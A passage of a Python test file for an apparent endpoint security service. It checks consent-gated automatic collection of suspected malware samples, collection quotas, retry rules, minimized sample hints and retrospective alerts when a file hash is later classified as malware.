    _feed(gw, org["device"], [ar.av_event("c2-q", "clean", sha256=SHA_ELF, path="/tmp/x.elf")])
    Exporter().run_once()
    [(_, kind, _, _, action_id)] = _requests(org["tenant"])
    payload = _action(action_id)["payload"]
    assert kind == "UploadSafestoreFile"
    assert (payload["guid"], payload["authorizeExport"], payload["purpose"]) == ("q-1", True, "sample")
    assert payload["justification"] == collect.REASON and "expectedSha256" not in payload


def test_auto_collect_gates(api, gw, org, auto, monkeypatch):
    # level 1: nothing
    _accept(api, org["admin"], 1)
    _feed(gw, org["device"], [_detection_with_file("c2-g1", SHA_ELF, path="/tmp/kworkerd")])
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    # an alert raised before the level 2 consent is not "new"
    _accept(api, org["admin"], 2)
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    # an agent that does not announce sample_collect never gets a purpose
    _announce(org["device"]["device_id"], {"schema": "1", "responseV1": "true"})
    _feed(gw, org["device"], [_detection_with_file("c2-g2", SHA_ELF, path="/tmp/kworkerd")])
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    _announce(org["device"]["device_id"])
    # the installation's switch
    monkeypatch.setattr(get_settings(), "intel_auto_collect_enabled", False)
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    monkeypatch.setattr(get_settings(), "intel_auto_collect_enabled", True)
    # an active allow entry
    with session_scope() as db:
        db.add(
            HashListEntry(tenant_id=org["tenant"], sha256=SHA_ELF, list="allow", score=90, state="active", comment="t")
        )
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    with session_scope() as db:
        db.execute(update(HashListEntry).where(HashListEntry.tenant_id == org["tenant"]).values(state="removed"))
    # closed as a false positive
    with session_scope() as db:
        db.execute(update(Alert).where(Alert.tenant_id == org["tenant"]).values(status="false_positive"))
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    # older than the window
    with session_scope() as db:
        db.execute(
            update(Alert)
            .where(Alert.tenant_id == org["tenant"], Alert.external_id == "c2-g2")
            .values(status="new", created_at=utc_now() - timedelta(days=2))
        )
    Exporter().run_once()
    assert _requests(org["tenant"]) == []
    # control: the same alert inside the window is collected
    with session_scope() as db:
        db.execute(
            update(Alert)
            .where(Alert.tenant_id == org["tenant"], Alert.external_id == "c2-g2")
            .values(created_at=utc_now())
        )
    Exporter().run_once()
    assert [r[0] for r in _requests(org["tenant"])] == [SHA_ELF]


def test_auto_collect_quotas(api, gw, org, auto, monkeypatch):
    other = enroll(gw, make_enrollment_token(org["tenant"]), hostname="srv-web-02")
    _announce(other["device_id"])
    hashes = [f"{i:02x}" * 32 for i in range(1, 5)]
    _accept(api, org["admin"], 2)
    _feed(gw, org["device"], [_detection_with_file(f"q-{i}", h, path=f"/tmp/m{i}") for i, h in enumerate(hashes[:3])])
    _feed(gw, other, [_detection_with_file("q-9", hashes[3], path="/tmp/m9")])
    monkeypatch.setattr(get_settings(), "intel_auto_collect_per_device_hour", 2)
    monkeypatch.setattr(get_settings(), "intel_auto_collect_per_hour", 3)
    Exporter().run_once()
    rows = _requests(org["tenant"])
    assert len(rows) == 3  # the tenant's quota
    with session_scope() as db:
        per = {}
        for r in db.execute(select(IntelAutoCollect).where(IntelAutoCollect.tenant_id == org["tenant"])).scalars():
            per[r.device_id] = per.get(r.device_id, 0) + 1
    assert sorted(per.values()) == [1, 2]  # at most 2 per device
    Exporter().run_once()
    assert len(_requests(org["tenant"])) == 3  # the hour is not over


def test_auto_collect_refusal_is_final_and_failures_retry(api, gw, org, auto):
    _accept(api, org["admin"], 2)
    _feed(
        gw,
        org["device"],
        [
            _detection_with_file("r-1", SHA_ELF, path="/tmp/kworkerd"),
            _detection_with_file("r-2", SHA_SCRIPT, path="/home/joao/.ssh/x.sh"),
        ],
    )
    Exporter().run_once()
    by_sha = {r[0]: r for r in _requests(org["tenant"])}
    assert set(by_sha) == {SHA_ELF, SHA_SCRIPT}
    _finish(by_sha[SHA_SCRIPT][4], "rejected", "sample_path_refused")  # the agent's own limit (C1)
    _finish(by_sha[SHA_ELF][4], "expired")  # the host was offline
    Exporter().run_once()
    rows = _requests(org["tenant"])
    states = [(r[0], r[2], r[3]) for r in rows]
    assert (SHA_SCRIPT, "refused", "sample_path_refused") in states
    assert (SHA_ELF, "failed", "expired") in states
    assert [r[0] for r in rows if r[2] == "requested"] == [SHA_ELF]  # asked again; the refused one never
    for _ in range(collect.MAX_ATTEMPTS):
        for r in _requests(org["tenant"]):
            if r[2] == "requested":
                _finish(r[4], "failed", "sample_rate_limited")
        Exporter().run_once()
    tries = [r for r in _requests(org["tenant"]) if r[0] == SHA_ELF]
    assert len(tries) == collect.MAX_ATTEMPTS and all(r[2] == "failed" for r in tries)


# ------------------------------------------------------------------------------------------------------ C3


def test_sample_hints_are_minimized():
    now = utc_now()
    assert minimize.sample_hints(
        ["rules", "behavioral", "rules", "hostname-x", ""], now - timedelta(days=3), 7, now
    ) == {
        "local_sources": ["rules", "behavioral"],
        "first_seen_days": 3,
        "prevalence_band": "6-50",
    }
    assert [minimize.prevalence_band(n) for n in (0, 1, 2, 5, 6, 50, 51)] == [
        None,
        "1",
        "2-5",
        "2-5",
        "6-50",
        "6-50",
        ">50",
    ]
    assert minimize.sample_hints([], None, 0, now) is None
    assert minimize.sample_hints([], now + timedelta(hours=1), 1, now)["first_seen_days"] == 0
    assert (
        minimize.sample_hints([], now - timedelta(days=99_999), 1, now)["first_seen_days"]
        == minimize.MAX_FIRST_SEEN_DAYS
    )


def test_hints_count_the_lake_and_fall_back_to_the_alerts(api, gw, org, intel_env, monkeypatch):
    other = enroll(gw, make_enrollment_token(org["tenant"]), hostname="srv-web-03")
    _feed(gw, org["device"], [_detection_with_file("h-1", SHA_ELF)])
    exec_row = ar.process(4242, 1, "/tmp/kworkerd", "/tmp/kworkerd -d", ts=int(utc_now().timestamp()) - 3 * 86400)
    exec_row["columns"]["sha256"] = SHA_ELF
    _feed(gw, other, [exec_row])
    with session_scope() as db:
        assert records.sample_hints(db, org["tenant"], SHA_ELF, utc_now()) == {
            "local_sources": ["rules"],
            "first_seen_days": 3,  # the execution three days ago, on another host
            "prevalence_band": "2-5",
        }

    def down(*a, **k):
        raise ApiError(503, "datalake_unavailable", "down")

    monkeypatch.setattr(records, "lake_observations", down)
    with session_scope() as db:
        assert records.sample_hints(db, org["tenant"], SHA_ELF, utc_now())["prevalence_band"] == "1"


# ------------------------------------------------------------------------------------------------------ C6


def _retro_alerts(tenant):
    with session_scope() as db:
        rows = db.execute(
            select(Alert).where(Alert.tenant_id == tenant, Alert.policy_id == INTEL_REPUTATION_POLICY)
        ).scalars()
        return {str(a.device_id): a.summary for a in rows}


def test_a_hash_that_becomes_known_alerts_every_device_that_saw_it(api, gw, org, intel_env, monkeypatch):
    seen_exec = enroll(gw, make_enrollment_token(org["tenant"]), hostname="srv-web-04")
    clean = enroll(gw, make_enrollment_token(org["tenant"]), hostname="srv-web-05")
    sha = "c6" * 32
    _feed(gw, org["device"], [_detection_with_file("c6-1", sha)])
    week_ago = int(utc_now().timestamp()) - 7 * 86400
    exec_row = ar.process(777, 1, "/tmp/payload", "/tmp/payload", ts=week_ago)
    exec_row["columns"]["sha256"] = sha
    _feed(gw, seen_exec, [exec_row])
    _accept(api, org["admin"], 1)
    _lookup(gw, clean, sha)  # an agent asks: queued; the intel does not know it yet
    Exporter().run_once()
    assert _retro_alerts(org["tenant"]) == {}
    # the Labs condemns it later; the verdict expires and is fetched again
    intel_env.verdicts[sha] = {"status": "known", "category": "malware", "name": "Linux/Labs.N2", "ttl": 3600}
    with session_scope() as db:
        db.get(IntelReputationCache, sha).expires_at = utc_now() - timedelta(seconds=1)
    _lookup(gw, clean, sha)

    def down(*a, **k):
        raise ApiError(503, "datalake_unavailable", "down")

    with monkeypatch.context() as m:  # the data lake down: the correlation waits
        m.setattr(records, "lake_observations", down)
        Exporter().run_once()
        with session_scope() as db:
            assert db.get(IntelReputationCache, sha).retro_pending_at is not None
    stats = Exporter().run_once()
    assert stats["retro_alerts"] == 2
    got = _retro_alerts(org["tenant"])
    assert set(got) == {org["device"]["device_id"], seen_exec["device_id"]}  # never the host that only asked
    for summary in got.values():
        assert summary["retrospective"] is True and summary["threat_name"] == "Linux/Labs.N2"
        assert summary["category"] == "malware" and summary["first_observed_at"]
    assert got[seen_exec["device_id"]]["first_observed_at"].startswith(
        (utc_now() - timedelta(days=7)).strftime("%Y-%m-%d")
    )
    with session_scope() as db:
        assert db.get(IntelReputationCache, sha).retro_pending_at is None
    # nothing repeats: neither the next cycles nor the lookup's own alert on a device that already has one
    Exporter().run_once()
    _lookup(gw, org["device"], sha)
    assert _retro_alerts(org["tenant"]) == got
    # the host that only looked it up now gets the lookup's (not retrospective) alert, once
    _lookup(gw, clean, sha)
    assert "retrospective" not in _retro_alerts(org["tenant"])[clean["device_id"]]


def test_retrospective_correlation_only_on_a_new_condemnation(api, gw, org, intel_env):
    sha = "c7" * 32
    _feed(gw, org["device"], [_detection_with_file("c7-1", sha)])
    _accept(api, org["admin"], 1)
    intel_env.verdicts[sha] = {"status": "suspicious", "category": "malware", "ttl": 3600}
    _lookup(gw, org["device"], sha)
    Exporter().run_once()
    assert _retro_alerts(org["tenant"]) == {}  # suspicious: informative only, no alert
    with session_scope() as db:
        assert db.get(IntelReputationCache, sha).retro_pending_at is None
